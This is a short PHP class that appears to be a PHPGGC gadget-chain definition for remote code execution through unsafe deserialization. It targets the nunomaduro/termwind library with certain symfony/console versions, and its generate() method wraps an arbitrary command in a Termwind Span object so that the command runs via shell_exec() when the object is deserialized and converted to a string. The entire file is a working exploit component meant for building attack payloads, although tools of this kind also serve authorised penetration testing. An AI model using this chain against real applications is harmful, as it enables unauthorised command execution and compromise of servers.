<?php

namespace GadgetChain\Termwind;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '1.10.0 <= 2.4.1+';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'nunomaduro/termwind with symfony/console >= 6.4.27, >= 7.3.5 or >= 8.0.0.
    The command runs through shell_exec() and its output is not returned.';

    public function generate(array $parameters)
    {
        return new \Termwind\Components\Span($parameters['command']);
    }
}
